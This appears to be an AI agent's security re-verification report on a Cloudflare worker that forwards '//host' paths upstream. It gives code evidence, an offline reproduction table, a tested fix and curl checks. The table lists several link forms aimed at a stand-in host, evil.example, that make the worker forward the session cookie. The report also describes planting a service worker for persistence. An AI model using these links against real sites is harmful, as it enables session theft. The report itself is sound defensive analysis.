# SEC-1 re-verification (Cloudflare worker forwards '//host' paths)

Verdict: partially confirmed. Code defect reproduced offline, exactly as claimed. Whether it is live on the Cloudflare edge is not verified. Severity: P1 now, P0 if the curl check below shows example.com content.

## Evidence (current files, nothing edited)
- tender_dashboard/cloudflare/worker.js:26: `new URL(url.pathname + url.search, env.APP_ORIGIN || DEFAULT_APP_ORIGIN)`. A pathname that starts with `//` is read as a scheme-relative URL, so the host becomes whatever follows the `//`.
- worker.js:64-65: every path that is not static goes to forward(). `//x` is not in STATIC (line 6-7), and there is no `_routes.json` in dist/, so the Pages worker receives every path.
- worker.js:27-29: all request headers (Cookie included) are copied; only `host` is removed. worker.js:47 returns the upstream response unmodified (status, body, Content-Type, any header such as Service-Worker-Allowed).
- dist/_worker.js is byte-identical to worker.js (sha256 prefix 827e8991d6b62938), which is unchanged from baseline_src. `.wrangler/cache/pages.json` (keys account_id and project_name=tender-radar) was written 2026-11-26 10:32, the same minute as the dist/ build. That matches a `wrangler pages deploy` of this code. dist/ matches the current sources (dashboard.html, sw.js, manifest, icons, pdf, banner all cmp-equal), so a redeploy ships only the worker change.
- app.py:41 sets SESSION_DAYS=400. app.py:83-84 sets the cookie with HttpOnly, SameSite=Lax and Path=/. Lax means the cookie is sent on a top-level link click. Path=/ means it is sent for `//evil/...`. app.py:49-57 and 60-71: the token is HMAC(user|expiry) and is not bound to a host, so the stolen value works directly against tender-radar-tau.vercel.app. app.py:95-96: each use renews it for 400 more days, so it only dies when TENDER_SESSION_SECRET or the password is rotated.
- sw.js:58-69: navigations to `//evil/...` are same-origin and not /api/, so the service worker passes them to the network with cookies. It does not block the attack. It also caches the attacker's page under that URL.
- dashboard.html:1350-1354 and every fetch/api() call use path-absolute `/api/...`. Nothing in the app requests a `//` path, so rejecting those paths is safe.

## Offline reproduction (agents/security/sec1_verify/harness.mjs, output in harness_out.txt)
fetch is stubbed, so nothing leaves the machine. Each link was parsed the way a browser parses it, then passed to the deployed worker.

| link clicked | path on the wire | worker fetched | cookie forwarded |
|---|---|---|---|
| `//evil.example/steal?x=1` | `//evil.example/steal` | https://evil.example/steal?x=1 | yes |
| `/\evil.example/steal` (real backslash) | `//evil.example/steal` | https://evil.example/steal | yes |
| `///evil.example/steal` | `///evil.example/steal` | https://evil.example/steal | yes |
| `/api/..//evil.example/steal` | `//evil.example/steal` | https://evil.example/steal | yes |
| `/%2e%2e//evil.example/steal` | `//evil.example/steal` | https://evil.example/steal | yes |
| `/%2F%2Fevil.example/steal` | unchanged | vercel (safe) | n/a |

- Persistence precondition: a `//evil.example/sw.js` request carrying `Service-Worker: script` returned the attacker's JS with `Service-Worker-Allowed: /` passed through. Script running on the origin could therefore register a scope-"/" service worker in place of /sw.js. After the fix, update checks for that script would get 400, and browsers keep the existing worker when an update check fails. So the fix alone would not remove a worker planted before it.
- The original harness (agents/security/worker_test/harness.mjs:9) wrote `'/\evil.example/steal'`. In JS that is just `/evil.example/steal`, so its "backslash" case never tested a backslash. The real backslash case is vulnerable too (see table).
- The Authorization header in the original evidence came from the harness. The dashboard never sends it, and browsers do not send it on a navigation. The real leak is the Cookie.

## Reachability (not verifiable offline)
Live only if Cloudflare's edge or the Pages platform passes `//` to `_worker.js` without merging it into `/`. Cloudflare's "Cloudflare" URL-normalization type does merge successive slashes. By default ("incoming" scope) that applies to rule evaluation, not to what the origin receives. I believe Workers normally see the raw path, but pages.dev is a Cloudflare-owned zone and I cannot confirm its settings. If the slashes are merged, the same links become `/evil.example/steal`, go to Vercel and return 404 (harness section 3).

Other preconditions for the attack:
- The attacker knows the pages.dev host. It is in the README and deploy_live.ps1.
- The victim is signed in on pages.dev, not only on vercel.app.
- The victim clicks one link on the real domain.

## Fix (tested on a scratch copy: worker_fixed.mjs via make_fixed.mjs)
In forward(), replace line 26 with:
```js
const origin = new URL(env.APP_ORIGIN || DEFAULT_APP_ORIGIN);
if (url.pathname.startsWith('//') || url.pathname.includes('\\')) return Response.json({ detail: 'Bad request' }, { status: 400 });
const target = new URL(origin);
target.pathname = url.pathname;
target.search = url.search;
if (target.origin !== origin.origin) return Response.json({ detail: 'Bad request' }, { status: 400 });
```
- All five attack forms return 400.
- 26 of 26 legitimate paths keep the same status, upstream URL and cookie: /, /sw.js, icons, /api/nic-pdf, /api/doc with encoded ids, exports, schedule POST/DELETE, /api/cron, and others.
- The pathname setter alone already pins the host. The `//` check and the origin check are belt and braces.

Deploy: `npm run deploy` in tender_dashboard/cloudflare. It runs build.mjs itself, and wrangler login is the user's step. Before deploying, keep a copy of dist/_worker.js, because there is no git. Cloudflare's Deployments page in the dashboard can also roll back.

## Verification (user, real network)
- Before the fix: `curl -s https://tender-radar-3lq.pages.dev//example.com/ | grep -c "Example Domain"`. 1 means it was live, 0 means it was not (Vercel answers 404). A 200 status alone is weaker evidence than finding the text.
- After the fix: the same URL with `-o /dev/null -w '%{http_code}'` returns 400 if the edge passes `//`. If the edge merges slashes it returns 404. `/api/me` should still return 200, and sign-in should still work on pages.dev.
- If it was live: rotate TENDER_SESSION_SECRET (or the password) in Vercel to revoke stolen sessions, which renew themselves. If abuse is suspected, clear site data for tender-radar-3lq.pages.dev on the manager's devices (a planted service worker survives the fix).
